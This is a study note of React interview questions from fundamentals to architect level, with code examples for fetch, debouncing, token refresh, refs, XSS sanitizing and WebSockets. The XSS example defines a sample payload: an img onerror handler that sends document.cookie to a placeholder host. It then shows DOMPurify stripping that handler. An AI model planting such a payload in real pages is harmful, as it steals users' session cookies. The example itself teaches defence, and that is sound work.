<!-- part: Interview Question Banks -->
# React Interview Questions by Category — Fundamentals to Architect Level
> From your notes · React · updated 4 Mar 2026

<!-- visual:start -->
## At a glance

> [!KEY]
> A categorized set of React interview questions starting with fundamentals. The most important ideas: the virtual DOM with reconciliation, props versus state, and one-way data flow.

```mermaid
flowchart LR
    A["React interview"] --> B["Fundamentals"]
    A --> C["Hooks"]
    A --> D["State management"]
    A --> E["Performance"]
    A --> F["Routing + forms"]
    B --> G["VDOM, JSX, props, state, keys"]
```

### Key points
- **React** - a JavaScript library for building component-based UIs.
- **Virtual DOM** - in-memory tree; React diffs it and patches the real DOM.
- **Reconciliation** - the diffing process, using keys to match list items.
- **JSX** - compiled by Babel or similar into createElement calls.
- **Props** - read-only inputs from parent to child.
- **State** - component-owned data; changing it triggers re-render.
- **Keys** - stable identity for list items.
- **Functional vs class** - functions with hooks are the modern default.

### Quick example
```tsx
function Child({ name }: { name: string }) {   // name is a prop
  const [age, setAge] = useState(25);          // age is state
  return <button onClick={() => setAge(age + 1)}>{name} is {age}</button>;
}
// Output: "John is 25", then "John is 26" after a click
// <Child name="John" />
```

> [!TIP]
> Answer props versus state with ownership: props are owned by the parent, state by the component itself.
<!-- visual:end -->

Here is the detailed explanation for the comprehensive list of React interview questions, categorized by section.

---

### 🟢 1. React Fundamentals

**What is React?**
React is an open-source JavaScript library created by Facebook for building user interfaces, specifically single-page applications (SPAs). It focuses on building reusable UI components and managing state efficiently.

**What are the key features of React?**
*   **Virtual DOM:** Improves performance by updating only changed parts.
*   **Component-Based:** Encourages reusable, isolated code blocks.
*   **Unidirectional Data Flow:** Data flows from parent to child (one-way).
*   **JSX:** Syntax extension to write HTML in JavaScript.

**What is the Virtual DOM?**
It is a lightweight JavaScript representation of the Real DOM. React updates the Virtual DOM first, compares it to the previous version (Diffing), and updates only the changed parts in the Real DOM (Reconciliation).

**How does React’s reconciliation algorithm work?**
It compares the new Virtual DOM tree with the old one using a "Diffing Algorithm". It updates the real DOM only where changes occurred, using keys to identify which items changed, were added, or were removed.

**What is JSX?**
JavaScript XML. It allows developers to write HTML-like syntax directly in JavaScript files.
**Transformation:** Babel transpiles JSX into `React.createElement()` calls, which return JavaScript objects.

**What are components in React?**
Independent, reusable pieces of UI. They accept inputs (props) and return React elements describing what should appear on the screen.

**Difference between functional and class components?**
*   **Functional:** Simple JS functions. Use Hooks for state/lifecycle. Easier to test/read.
*   **Class:** ES6 classes extending `React.Component`. Use `render()` and lifecycle methods.

**What are props?**
Inputs passed from parent to child components. They are read-only (immutable).

**What is state?**
Data managed within a component. It is mutable (via `useState` or `setState`) and changes trigger re-renders.

**Difference between props and state?**
Props are passed *to* a component (external, immutable). State is managed *inside* a component (internal, mutable).

**What is one-way data binding?**
Data flows in one direction (downwards). Parent updates state -> Child receives new props. Child cannot modify parent state directly.

**Purpose of keys in lists?**
Keys give elements a stable identity. They help React identify which items have changed, added, or removed, preventing bugs and inefficiencies during updates.

**What happens when state changes?**
1. React creates a new Virtual DOM tree.
2. Diffing algorithm compares it with the old one.
3. Only the changed node is updated in the Real DOM.
4. UI re-renders.

**What is React Fiber?**
The new reconciliation engine in React 16+. It enables incremental rendering (splitting work into chunks), allowing React to pause/resume work, prioritizing high-priority updates (like typing) over low-priority ones (like data fetching).

**What are fragments?**
`<React.Fragment>` or `<>` allows grouping children without adding extra DOM nodes (e.g., avoiding unnecessary `<div>` wrappers).

**What is strict mode?**
A tool (`<React.StrictMode>`) that highlights potential problems in the application (like unsafe lifecycles, deprecated APIs) during development. It runs components twice to detect side effects. It has no production impact.

**Difference between controlled and uncontrolled components?**
*   **Controlled:** React state drives the input value (single source of truth).
*   **Uncontrolled:** The DOM handles its own state; React uses `ref` to access values.

**What is lifting state up?**
Moving shared state to the closest common ancestor of components that need it. This allows multiple child components to sync data via the parent.

**What are synthetic events?**
Cross-browser wrappers around native browser events. They ensure events behave consistently across all browsers.

---

### 🟢 2. React Hooks

**What are hooks?**
Functions that let you "hook into" React state and lifecycle features from functional components.

**Why were hooks introduced?**
To allow state/logic reuse in functional components, simplify complex components (replacing lifecycle methods), and avoid the confusion of `this` in class components.

**What is useState?**
A hook that adds state to functional components. Returns `[currentValue, setterFunction]`.

**What is useEffect?**
Performs side effects (data fetching, subscriptions, DOM manipulation) in functional components.

**What are dependencies in useEffect?**
An array passed as the second argument. The effect only runs if values in this array change.

**What is cleanup in useEffect?**
A function returned inside `useEffect`. It runs when the component unmounts or before the effect runs again. Used to cancel subscriptions/timers.

**What is useRef?**
Returns a mutable ref object (`{ current: ... }`). It persists across renders but does not trigger re-renders. Used for DOM access or storing mutable values.

**What is useMemo?**
Memoizes a calculated value. Only recalculates when dependencies change. Useful for expensive computations.

**What is useCallback?**
Memoizes a function definition. Returns the same function instance unless dependencies change. Useful for passing callbacks to child components wrapped in `React.memo`.

**What is useContext?**
Consumes a Context object. Allows subscribing to context changes without nesting (avoids prop drilling).

**What is useReducer?**
An alternative to `useState` for complex state logic. Accepts `(reducer, initialState)` and returns `[state, dispatch]`.

**When should you use useReducer instead of useState?**
When state logic is complex (multiple sub-values), or when the next state depends on the previous one.

**What is useLayoutEffect?**
Fires synchronously after all DOM mutations but before the browser paints. Use it for reading layout (e.g., scroll position) and triggering synchronous re-renders.

**What is useImperativeHandle?**
Customizes the instance value exposed to parent components when using `ref`.

**What is useTransition?**
Allows you to mark state updates as "non-urgent" (transitions), keeping the UI responsive for urgent updates (like typing).

**What is useDeferredValue?**
Defers updating a part of the UI (e.g., a search list) to prioritize urgent updates (e.g., the input field itself).

**What are custom hooks?**
JavaScript functions starting with `use` that call other hooks. They allow extracting component logic into reusable functions.

**How do you prevent infinite loops in useEffect?**
Ensure you don't update state inside `useEffect` without a proper dependency check or condition, and ensure dependencies are stable (not changing every render).

**What happens if dependency array is empty?**
`useEffect` runs only once, similar to `componentDidMount`.

**How do you fetch data using hooks?**
Use `useEffect` with an empty dependency array to fetch on mount, and store the result in `useState`.

---

### 🟡 3. Component Lifecycle

**What are lifecycle methods in class components?**
Methods that run at specific phases: `componentDidMount`, `componentDidUpdate`, `componentWillUnmount`.

**What replaces componentDidMount?**
`useEffect(() => { ... }, [])` (with empty dependency array).

**What replaces componentWillUnmount?**
The cleanup function in `useEffect`: `useEffect(() => { return () => { /* cleanup */ } }, [])`.

**Phases of lifecycle:**
*   **Mounting:** Constructor -> `getDerivedStateFromProps` -> Render -> `componentDidMount`.
*   **Updating:** New Props/State -> `shouldComponentUpdate` -> Render -> `componentDidUpdate`.
*   **Unmounting:** `componentWillUnmount`.

**What are error boundaries?**
React components that catch JavaScript errors anywhere in their child component tree, log those errors, and display a fallback UI.

**How do you create an error boundary?**
Create a class component defining `static getDerivedStateFromError()` or `componentDidCatch()`.

**When does React re-render?**
When `setState` is called, `props` change, or parent re-renders (unless optimized).

**How to prevent unnecessary re-renders?**
Use `React.memo` for functional components, `PureComponent` for classes, `useCallback`, or `useMemo`.

---

### 🟡 4. Forms & Validation

**How do you handle forms?**
Use controlled components (state holds input values) and `onChange` handlers.

**Controlled vs Uncontrolled inputs?**
*   **Controlled:** React state drives the value.
*   **Uncontrolled:** DOM drives the value, accessed via `ref`.

**How do you validate forms?**
Manual validation in `onChange`/`onSubmit`, or libraries like **React Hook Form** or **Formik**.

**How do you implement custom validation?**
Write validation functions that check the state against criteria (e.g., regex for email) and set an `errors` state object.

**How to prevent default form submission?**
Call `event.preventDefault()` in the submit handler.

**How do you handle large forms efficiently?**
Use `useReducer` to manage a single state object, or use a form library (React Hook Form) which minimizes re-renders by using refs/uncontrolled components internally.

**How do you reset a form?**
Controlled: Set state back to initial values. React Hook Form: `reset()` method.

**How do you handle file uploads?**
Use an uncontrolled input (`type="file"`) and access `event.target.files[0]` via a ref or event handler.

**How do you implement async validation?**
Check the value against an API. Use debounce to avoid hitting the API on every keystroke.

---

### 🟠 5. API Calls & Data Fetching

**How do you make API calls?**
Using `fetch` (native) or `axios` (library) inside `useEffect` or event handlers.

**Difference between fetch and axios?**
*   **Fetch:** Native, requires manual JSON parsing (`res.json()`), doesn't reject on HTTP errors (e.g., 404).
*   **Axios:** Library, automatic JSON transform, better error handling, request/response interceptors, timeouts.

**How do you cancel API requests?**
*   **Fetch:** Use `AbortController`.
*   **Axios:** Use `CancelToken` (older) or `AbortController` (newer).

**How do you handle loading and error states?**
Use boolean state variables: `isLoading`, `isError`.

**How do you handle multiple API calls?**
`Promise.all` to run in parallel, or sequential `await` calls.

**What is React Query?**
A library for fetching, caching, synchronizing, and updating server state. It removes the need for manual `useEffect` boilerplate.

**What is SWR?**
"Stale-While-Revalidate". A lightweight library for data fetching that returns cached data first, then revalidates in the background.

**How do you implement polling?**
Use `setInterval` inside `useEffect` to trigger fetch calls periodically, or use built-in options in React Query (`refetchInterval`).

**How do you debounce API calls?**
Use a lodash `debounce` function or a custom hook that delays the execution of the API call until the user stops typing.

**How do you prevent duplicate API calls?**
Use a ref flag to track if a request is in progress (`isLoading`) or use libraries like React Query which deduplicate automatically.

---

### 🔵 6. State Management

**What is Context API?**
A built-in React structure to pass data through the component tree without manually passing props at every level (`createContext`, `Provider`).

**When should you use Context?**
For global data accessed by many components (e.g., Theme, User Auth, Locale). Avoid for high-frequency updates.

**What is Redux?**
A predictable state container for JS apps. It centralizes app state in a single store.

**What are Redux principles?**
1. Single source of truth (Store).
2. State is read-only (Actions).
3. Changes are made with pure functions (Reducers).

**What is Redux Toolkit?**
The official, opinionated, batteries-included toolset for efficient Redux development. It simplifies store setup, reducers, and eliminates "boilerplate".

**What are actions?**
Plain JavaScript objects that describe *what happened*. Must have a `type` property.

**What are reducers?**
Pure functions that take `state` and `action` and return a new state.

**What is middleware?**
Code that intercepts actions before they reach the reducer. Used for async logic (API calls).

**What is Redux Thunk?**
Middleware that allows you to write action creators that return a function instead of an action. Used for async dispatches.

**What is Redux Saga?**
Middleware that uses ES6 Generators to handle side effects. More complex but powerful for complex async flows.

**What is Zustand?**
A small, fast, and scalable state-management solution using simplified flux principles. Less boilerplate than Redux.

**What is Recoil?**
A state management library for React that uses atoms and selectors to manage state in a graph-like structure.

**How do you persist state?**
Use `localStorage` or `sessionStorage`. In Redux, use `redux-persist` library.

**What is normalization in Redux?**
Storing data in a flat structure (like a database) by IDs to avoid deep nesting and improve lookup performance.

**How do you handle optimistic updates?**
Update the UI immediately (assuming success) before the server confirms, and revert if the API fails.

---

### 🔴 7. Performance Optimization

**What is memoization?**
Caching results of expensive function calls and returning the cached result when the same inputs occur.

**What is React.memo?**
A HOC that memoizes a functional component. It only re-renders if props change.

**What is lazy loading?**
Delaying the loading of a component until it is needed (e.g., `React.lazy`).

**What is code splitting?**
Splitting the app bundle into smaller chunks loaded on demand.

**What is Suspense?**
A component that lets you wait for code to load (lazy components) or data to fetch, showing a fallback UI (loading spinner) in the meantime.

**What is concurrent rendering?**
React 18 feature allowing React to prepare multiple versions of the UI simultaneously, keeping the app responsive during heavy renders.

**How do you optimize large lists?**
Virtualization (Windowing) – render only items visible in the viewport using libraries like `react-window`.

**What is virtualization?**
Technique of rendering only the visible portion of a large list to reduce DOM nodes.

**What are PureComponents?**
Class components that automatically implement `shouldComponentUpdate` with a shallow comparison of props/state.

**How do you analyze bundle size?**
`source-map-explorer` or `webpack-bundle-analyzer`.

**How do you reduce re-renders?**
`React.memo`, `useCallback`, `useMemo`, moving state down, and component composition.

**What is tree shaking?**
Dead code elimination. Modern bundlers remove unused code from the final bundle.

**What is hydration?**
Process of attaching event listeners to the static HTML rendered by the server (SSR) to make it interactive.

**What is server-side rendering?**
Rendering React components to HTML on the server before sending it to the client. Improves SEO and First Contentful Paint (FCP).

---

### 🟣 8. Routing

**What is React Router?**
Standard routing library for React. Keeps UI in sync with the URL.

**What is BrowserRouter?**
Uses HTML5 history API (`pushState`, `popstate`) to keep UI in sync with URL. Clean URLs (e.g., `/home`).

**What is HashRouter?**
Uses URL hash (`#`) for routing. Used for legacy servers or static file servers that don't support history API (e.g., `/index.html#/home`).

**What are dynamic routes?**
Routes defined with parameters (e.g., `/user/:id`).

**How do you pass route parameters?**
Use `useParams` hook or `match.params` in class components.

**What is nested routing?**
Rendering routes inside other routes (child routes). Used for complex layouts.

**How do you protect routes?**
Create a wrapper component (e.g., `<PrivateRoute />`) that checks auth status. If not authenticated, redirect to login; otherwise, render the component.

**What is lazy-loaded routing?**
Using `React.lazy` and `Suspense` to load route components only when the specific URL is visited.

**What is useNavigate?**
Hook to navigate programmatically (replacement for `useHistory`).

**How do you handle 404 pages?**
Create a catch-all route at the end of the route definitions: `<Route path="*" element={<NotFound />} />`.

---

### 🟤 9. Security

**How do you prevent XSS?**
React escapes content in JSX by default. Avoid using `dangerouslySetInnerHTML`. Sanitize user input.

**What is dangerouslySetInnerHTML?**
React's replacement for `innerHTML`. It allows inserting raw HTML. **Dangerous** if the content is user-generated (XSS risk).

**How do you store JWT securely?**
HttpOnly cookies (prevents JS access/XSS). Avoid localStorage if possible (vulnerable to XSS).

**How do you prevent CSRF?**
Use Anti-CSRF tokens (cookies) or SameSite cookie attributes.

**How do you implement role-based access?**
Store roles in JWT/State. Use Higher-Order Components (HOCs) or wrapper components to check roles before rendering protected routes/UI elements.

**How do you handle token expiration?**
Use Refresh Tokens. Intercept 401 responses, call refresh endpoint, update tokens, and retry the original request.

**How do you secure API calls?**
Use HTTPS. Send tokens in Authorization headers. Validate inputs on the backend.

**How do you prevent clickjacking?**
Set `X-Frame-Options: DENY` or `Content-Security-Policy: frame-ancestors 'none'` headers on the server.

**How do you sanitize inputs?**
Use libraries like DOMPurify to clean HTML strings before rendering.

**How do you handle authentication securely?**
Use standard protocols (OAuth2, OpenID Connect). Never store passwords in frontend code. Use short-lived access tokens and long-lived refresh tokens.

---

### ⚫ 10. Testing

**What is Jest?**
A JavaScript testing framework (Test Runner) used for unit testing React components.

**What is React Testing Library?**
A library to test React components by simulating user behavior (finding elements by text, role) rather than implementation details.

**How do you test components?**
Render them, simulate actions (click/type), and assert on the output (text presence, UI state).

**How do you mock API calls?**
Use `jest.fn()` to create mock functions or `jest.mock` to mock entire modules (like `axios`).

**What is snapshot testing?**
Capturing the rendered output of a component and comparing it to a reference file. Fails if the UI changes unexpectedly.

**How do you test hooks?**
Use `@testing-library/react-hooks` for isolated testing, or test them within a component wrapper.

**How do you test Redux?**
Test reducers (pure functions) and actions separately. Use a mock store for integration tests.

**What is Cypress?**
End-to-End (E2E) testing framework that runs in the browser to test the full application flow.

**How do you test routing?**
Verify the URL changes after navigation or check if specific route components rendered.

**How do you improve test coverage?**
Ensure tests cover branches (if/else), statements, functions, and lines. Focus on critical business logic.

---

### 🔥 11. Advanced & Architect Level

**How to design scalable React architecture?**
Use Feature-Sliced Design or Domain-Driven Design. Group by feature (e.g., `Auth/`, `Dashboard/`) rather than type (`components/`, `actions/`). Shared `core/` and `ui/` libraries.

**How to implement micro-frontends?**
**Module Federation** (Webpack 5) or **Single-SPA**. Allows different teams to deploy independent parts of the app.

**How to handle multi-tenant apps?**
Dynamic configuration loading based on the URL or user metadata. Theming and separate API endpoints per tenant.

**How to design authentication architecture?**
Auth Wrapper (Context) that checks token validity, handles refresh logic, and provides user state to the app. Private Route guards.

**How to implement token refresh logic?**
**Silent Refresh:** Use `axios` interceptors. If a request fails with 401, pause requests, refresh token, update header, retry original request.

**How to prevent race conditions?**
**AbortController** to cancel pending requests. Or use a flag (`isMounted`) to check if the component is still mounted before setting state.

**How to handle 1 million records?**
Virtualization (React Window). Pagination on the server-side. Avoid client-side filtering/sorting.

**How to implement WebSocket updates?**
Use a Context or Service that opens a socket connection. Push updates to state (Redux/Context). Use `useEffect` to subscribe/unsubscribe.

**How to handle offline-first architecture?**
**Service Workers** (PWA). Cache API responses. Use libraries like `redux-offline` or `react-query` with persistence to queue mutations when offline.

**How to implement error boundaries globally?**
Wrap the root App component (`<App />`) in an Error Boundary to catch crashes and show a generic fallback UI.

**How to design retry logic?**
Exponential backoff strategy. Libraries like `axios-retry` or React Query's `retry` option.

**How to implement request deduplication?**
React Query handles this automatically. Manually, use a Map to track pending promises and return the same promise for duplicate requests.

**How to optimize SSR performance?**
Streaming SSR (React 18). Caching rendered HTML (CDN). Code splitting. Minimizing blocking data fetches (Suspense).

**How to manage shared state across micro-frontends?**
Custom Events, Shared Storage, or a Global State Manager (like Zustand) injected via the Shell/Container app.

**How to debug production-only issues?**
Source Maps (hidden). Logging services (Sentry, Datadog). React DevTools in production mode (limited).

**How to handle memory leaks?**
Cleanup `useEffect` (subscriptions/timers). Cancel pending API requests. Avoid closures holding stale state.

**How to design feature flags?**
Use a service (LaunchDarkly) or a configuration file. Wrap features in conditional logic (`if (flags.newFeature)`).

**How to implement real-time dashboards?**
WebSockets (Socket.io) or Server-Sent Events (SSE). Throttle updates to prevent UI freezing. Use `useTransition` for smooth rendering of large data.

**How to manage large team code structure?**
Monorepo (Nx/TurboRepo). Strict linting rules (ESLint/Prettier). CI/CD pipelines. Code ownership file (CODEOWNERS).

**How to future-proof a React app?**
Write modular code. Strictly type with TypeScript. Avoid deprecated APIs. Keep libraries updated. Use standard patterns (Hooks, Context) over custom hacks.

<!-- examples:start -->
## More examples & practice

The question bank gives short text answers. Here are six questions from it whose answers are much stronger with code: fetch vs axios, debouncing, token refresh, `useImperativeHandle`, XSS sanitizing and WebSocket cleanup.

### Example 1 — "Difference between fetch and axios?" (HTTP errors)
The note says fetch does not reject on HTTP errors like 404. This shows the bug and the fix next to axios.
```ts
// fetch: a 404 or 500 still RESOLVES. You must check res.ok yourself.
async function getUserFetch(id: number) {
  const res = await fetch(`/api/users/${id}`);
  if (!res.ok) throw new Error(`HTTP ${res.status}`);
  return (await res.json()) as { id: number; name: string };
}

// axios: non-2xx REJECTS, and JSON is parsed for you
import axios from "axios";

async function getUserAxios(id: number) {
  try {
    const { data } = await axios.get<{ id: number; name: string }>(`/api/users/${id}`, {
      timeout: 5000,
    });
    return data;
  } catch (err) {
    if (axios.isAxiosError(err)) {
      console.error(err.response?.status, err.message);
    }
    throw err;
  }
}
```
```text
GET /api/users/999  (server returns 404)
fetch without res.ok check -> res.json() runs on the error body, UI shows wrong data
fetch with res.ok check    -> Error: HTTP 404
axios                      -> AxiosError: Request failed with status code 404
```
**Why it matters:** forgetting `res.ok` is the most common fetch bug in interviews and in real code.

### Example 2 — "How do you debounce API calls?" with a custom hook
Typing "react" should send one request, not five. The hook returns a value that only changes after the user pauses.
```tsx
import { useEffect, useState } from "react";

export function useDebounce<T>(value: T, delayMs = 400): T {
  const [debounced, setDebounced] = useState(value);

  useEffect(() => {
    const id = setTimeout(() => setDebounced(value), delayMs);
    return () => clearTimeout(id); // each keystroke cancels the previous timer
  }, [value, delayMs]);

  return debounced;
}

export function Search() {
  const [query, setQuery] = useState("");
  const debouncedQuery = useDebounce(query);
  const [results, setResults] = useState<string[]>([]);

  useEffect(() => {
    if (!debouncedQuery) return setResults([]);
    const controller = new AbortController();
    fetch(`/api/search?q=${encodeURIComponent(debouncedQuery)}`, { signal: controller.signal })
      .then(r => r.json())
      .then(setResults)
      .catch(e => e.name !== "AbortError" && console.error(e));
    return () => controller.abort(); // also solves the race condition
  }, [debouncedQuery]);

  return (
    <>
      <input value={query} onChange={e => setQuery(e.target.value)} />
      <ul>{results.map(r => <li key={r}>{r}</li>)}</ul>
    </>
  );
}
```
**Why it matters:** debounce reduces how many requests you send, and `AbortController` makes sure only the latest one can update the UI.

### Example 3 — "How to implement token refresh logic?" with an axios interceptor
The note says to pause requests, refresh and retry. The tricky part is that five parallel 401s must trigger only one refresh call.
```ts
import axios, { AxiosError, InternalAxiosRequestConfig } from "axios";

export const api = axios.create({ baseURL: "/api", withCredentials: true });

type RetryConfig = InternalAxiosRequestConfig & { _retried?: boolean };

let refreshPromise: Promise<unknown> | null = null; // shared by all failed requests

api.interceptors.response.use(
  response => response,
  async (error: AxiosError) => {
    const original = error.config as RetryConfig | undefined;

    if (error.response?.status === 401 && original && !original._retried) {
      original._retried = true;

      // First 401 starts the refresh; the others wait for the same promise
      refreshPromise ??= axios
        .post("/api/auth/refresh", null, { withCredentials: true })
        .finally(() => { refreshPromise = null; });

      try {
        await refreshPromise;       // new access cookie is now set
        return api(original);       // retry the original request once
      } catch {
        window.location.assign("/login"); // refresh token expired too
      }
    }
    return Promise.reject(error);
  }
);
```
```text
5 parallel requests, access token expired:
GET /orders  -> 401
GET /cart    -> 401   (4 more 401s)
POST /auth/refresh   <- sent ONCE
GET /orders  -> 200   (retried)
GET /cart    -> 200   (retried)
```
> [!IMPORTANT]
> The `_retried` flag stops an infinite loop if the retried request returns 401 again.

**Why it matters:** this is a typical architect-level follow-up: "what happens when many requests fail at once?"

### Example 4 — "What is useImperativeHandle?" exposing only a small API
A parent needs to call `play()` and `pause()` on a video player, but should not get the raw `<video>` element.
```tsx
import { forwardRef, useImperativeHandle, useRef } from "react";

export type PlayerHandle = { play: () => void; pause: () => void };

export const VideoPlayer = forwardRef<PlayerHandle, { src: string }>(
  function VideoPlayer({ src }, ref) {
    const videoRef = useRef<HTMLVideoElement>(null);

    // The parent's ref receives THIS object, not the DOM node
    useImperativeHandle(ref, () => ({
      play: () => { void videoRef.current?.play(); },
      pause: () => videoRef.current?.pause(),
    }), []);

    return <video ref={videoRef} src={src} />;
  }
);

export function Lesson() {
  const player = useRef<PlayerHandle>(null);
  return (
    <>
      <VideoPlayer ref={player} src="/intro.mp4" />
      <button onClick={() => player.current?.play()}>Play</button>
      <button onClick={() => player.current?.pause()}>Pause</button>
    </>
  );
}
```
**Why it matters:** it keeps a clear public API for the child. In React 19 you can receive `ref` as a normal prop, but `useImperativeHandle` works the same way.

### Example 5 — "How do you sanitize inputs / prevent XSS?" with DOMPurify
React escapes `{text}` automatically. The danger is `dangerouslySetInnerHTML`, for example when showing HTML from a rich-text editor.
```tsx
import DOMPurify from "dompurify";

const evil = `<p>Hello</p><img src=x onerror="fetch('https://evil.test/?c='+document.cookie)">`;

// Safe by default: shown as text, tags are visible
export const Escaped = () => <div>{evil}</div>;

// DANGEROUS: the onerror handler runs
export const Unsafe = () => <div dangerouslySetInnerHTML={{ __html: evil }} />;

// OK: onerror is stripped before rendering
export const Safe = () => (
  <div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(evil) }} />
);
```
```text
DOMPurify.sanitize(evil)  ->  <p>Hello</p><img src="x">
```
**Why it matters:** the rule is "escape by default, sanitize on every use of `dangerouslySetInnerHTML`, and also validate on the server".

### Example 6 — "How to implement WebSocket updates?" and avoid leaks
Open one socket per component mount, update state on each message, and always close it on cleanup.
```tsx
import { useEffect, useRef, useState } from "react";

type Price = { symbol: string; price: number };

export function useLivePrices(url: string) {
  const [prices, setPrices] = useState<Record<string, number>>({});
  const [connected, setConnected] = useState(false);

  useEffect(() => {
    const ws = new WebSocket(url);
    ws.onopen = () => setConnected(true);
    ws.onclose = () => setConnected(false);
    ws.onmessage = event => {
      const msg = JSON.parse(event.data) as Price;
      setPrices(prev => ({ ...prev, [msg.symbol]: msg.price }));
    };

    return () => ws.close(); // unmount or url change: no leaked connection
  }, [url]);

  return { prices, connected };
}

export function Ticker() {
  const { prices, connected } = useLivePrices("wss://example.test/prices");
  return (
    <>
      <p>{connected ? "Live" : "Reconnecting..."}</p>
      <ul>
        {Object.entries(prices).map(([symbol, p]) => <li key={symbol}>{symbol}: {p}</li>)}
      </ul>
    </>
  );
}
```
**Why it matters:** this is also a direct answer to "How to handle memory leaks?" in the note: every subscription needs a cleanup.

### Practice
1. In Example 2, what happens if the user types "re" and then quickly clears the box?
   **Answer:** The debounced value becomes `""` after the delay, the effect clears the results and returns early, and the cleanup aborts any older request.
2. Why does Example 3 store the refresh call in a shared `refreshPromise` instead of calling refresh in every 401 handler?
   **Answer:** Many parallel 401s would send many refresh calls, and refresh tokens are often single-use, so all but the first would fail and log the user out.
3. Which one of `{html}` or `dangerouslySetInnerHTML={{ __html: html }}` is vulnerable to XSS, and why?
   **Answer:** Only `dangerouslySetInnerHTML`. `{html}` is escaped into text, while the other inserts raw HTML that can contain script-running attributes.
<!-- examples:end -->
